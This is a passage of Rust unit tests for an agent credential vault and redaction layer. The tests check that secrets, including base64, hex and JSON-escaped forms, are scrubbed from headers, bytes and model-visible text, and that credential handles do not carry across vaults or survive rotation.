            &b64_url_enc,
            &json_esc,
            &hex_lo,
            &hex_up,
        ] {
            assert!(
                !redacted.contains(variant),
                "variant leaked after redact_text: {variant}"
            );
        }

        // Header NAME scrubbing (including lowercase HTTP/1 header names)
        let resp_hdrs: HeaderList = [(format!("x-leak-{hex_lo}"), format!("val={secret}"))]
            .into_iter()
            .collect();
        let clean_hdrs = injected.redactor.redact_headers(&resp_hdrs);
        for (k, v) in clean_hdrs.iter() {
            assert!(!k.contains(&hex_lo));
            assert!(!v.contains(secret));
        }

        // Binary-prefixed byte scrubbing
        let mut bin = b"\x89PNG\r\n\x1a\n\x00\x00\x00\x00".to_vec();
        bin.extend_from_slice(secret.as_bytes());
        bin.extend_from_slice(b"\x00tail");
        let (clean_bin, modified) = injected.redactor.redact_bytes(&bin);
        assert!(modified);
        assert!(
            !clean_bin
                .windows(secret.len())
                .any(|w| w == secret.as_bytes())
        );
        assert!(
            clean_bin
                .windows(REDACTED_MARKER.len())
                .any(|w| w == REDACTED_MARKER.as_bytes())
        );

        // Zeroize clears all sensitive buffers in-place
        let mut to_wipe = injected;
        to_wipe.zeroize();
        assert!(to_wipe.url.is_empty());
        assert!(to_wipe.headers.is_empty());
        assert!(to_wipe.body.is_empty());
        Ok(())
    }

    #[test]
    fn the_token_after_any_scheme_is_scrubbed_on_its_own() -> Result<(), Box<dyn std::error::Error>>
    {
        const TOKEN: &str = "q7Lm2Zx9Pw4Tn8";
        for scheme in ["JWT", "Session", "OAuth", "Hawk"] {
            let broker = AgentVaultBroker::ephemeral();
            let value = format!("{scheme} {TOKEN}");
            broker.set_role_credential(AuthRole::UserA, "Authorization", &value)?;
            let (header, handle) = broker.role_header(AuthRole::UserA).ok_or("not stored")?;
            let policy = ScopePolicy::new(vec!["127.0.0.1:3000".to_string()], vec![], true);
            let named = broker.granting(&[&handle]);
            let headers: HeaderList = [(header, handle)].into_iter().collect();
            let sent = named.inject_http_request(
                "test",
                "GET",
                "http://127.0.0.1:3000/",
                &headers,
                b"",
                &policy,
                None,
                &WrittenHandles::of("http://127.0.0.1:3000/", &headers, b""),
            )?;
            let echo = format!(r#"{{"you_sent":"{TOKEN}"}}"#);
            assert!(
                !sent.redactor.redact_text(&echo).contains(TOKEN),
                "{scheme}"
            );
            let scrubber = crate::ModelVisibleScrubber::new(Some(&broker));
            assert!(!scrubber.scrub(&echo).contains(TOKEN), "{scheme}");
            let line = format!("Authorization: {value}");
            assert!(
                !crate::ModelVisibleScrubber::new(None)
                    .scrub(&line)
                    .contains(TOKEN),
                "{scheme}"
            );
        }
        Ok(())
    }

    #[test]
    fn where_two_secrets_overlap_the_longer_one_is_scrubbed() {
        let redactor = ResponseRedactor::from_secrets(vec![
            Zeroizing::new("abcd1234".to_string()),
            Zeroizing::new("1234efgh5678".to_string()),
        ]);
        assert_eq!(
            redactor.redact_text("x abcd1234efgh5678 abcd1234"),
            format!("x abcd{REDACTED_MARKER} {REDACTED_MARKER}")
        );
    }

    #[test]
    fn a_hex_echo_in_any_case_is_scrubbed() {
        let redactor = ResponseRedactor::from_secrets(vec![Zeroizing::new("kz9Qm2".to_string())]);
        for echo in ["6b7a39516d32", "6B7A39516D32", "6b7A39516D32"] {
            assert!(!redactor.redact_text(echo).contains(echo), "{echo}");
            assert!(redactor.redact_bytes(echo.as_bytes()).1, "{echo}");
        }
    }

    #[test]
    fn a_role_handle_of_one_vault_names_nothing_in_another()
    -> Result<(), Box<dyn std::error::Error>> {
        // Two processes, each with its own vault: a row recorded by one is replayed by the other.
        let first = AgentVaultBroker::ephemeral();
        first.set_role_credential(AuthRole::UserA, "Authorization", "Bearer first-9Qm2Lx")?;
        let (header, recorded) = first.role_header(AuthRole::UserA).ok_or("not stored")?;
        let second = AgentVaultBroker::ephemeral();
        second.set_role_credential(AuthRole::UserA, "Authorization", "Bearer second-9Qm2Lx")?;
        let policy = ScopePolicy::new(vec!["127.0.0.1:3000".to_string()], vec![], true);
        let send = |broker: &AgentVaultBroker| {
            let headers: HeaderList = [(header.clone(), recorded.clone())].into_iter().collect();
            broker.granting(&[&recorded]).inject_http_request(
                "test",
                "GET",
                "http://127.0.0.1:3000/",
                &headers,
                b"",
                &policy,
                None,
                &WrittenHandles::of("http://127.0.0.1:3000/", &headers, b""),
            )
        };
        assert!(send(&second).is_err());
        // The same process rotating the credential retires the handle too.
        assert!(send(&first).is_ok());
        first.set_role_credential(AuthRole::UserA, "Authorization", "Bearer rotated-9Qm2Lx")?;
        assert!(send(&first).is_err());
        Ok(())
    }
}
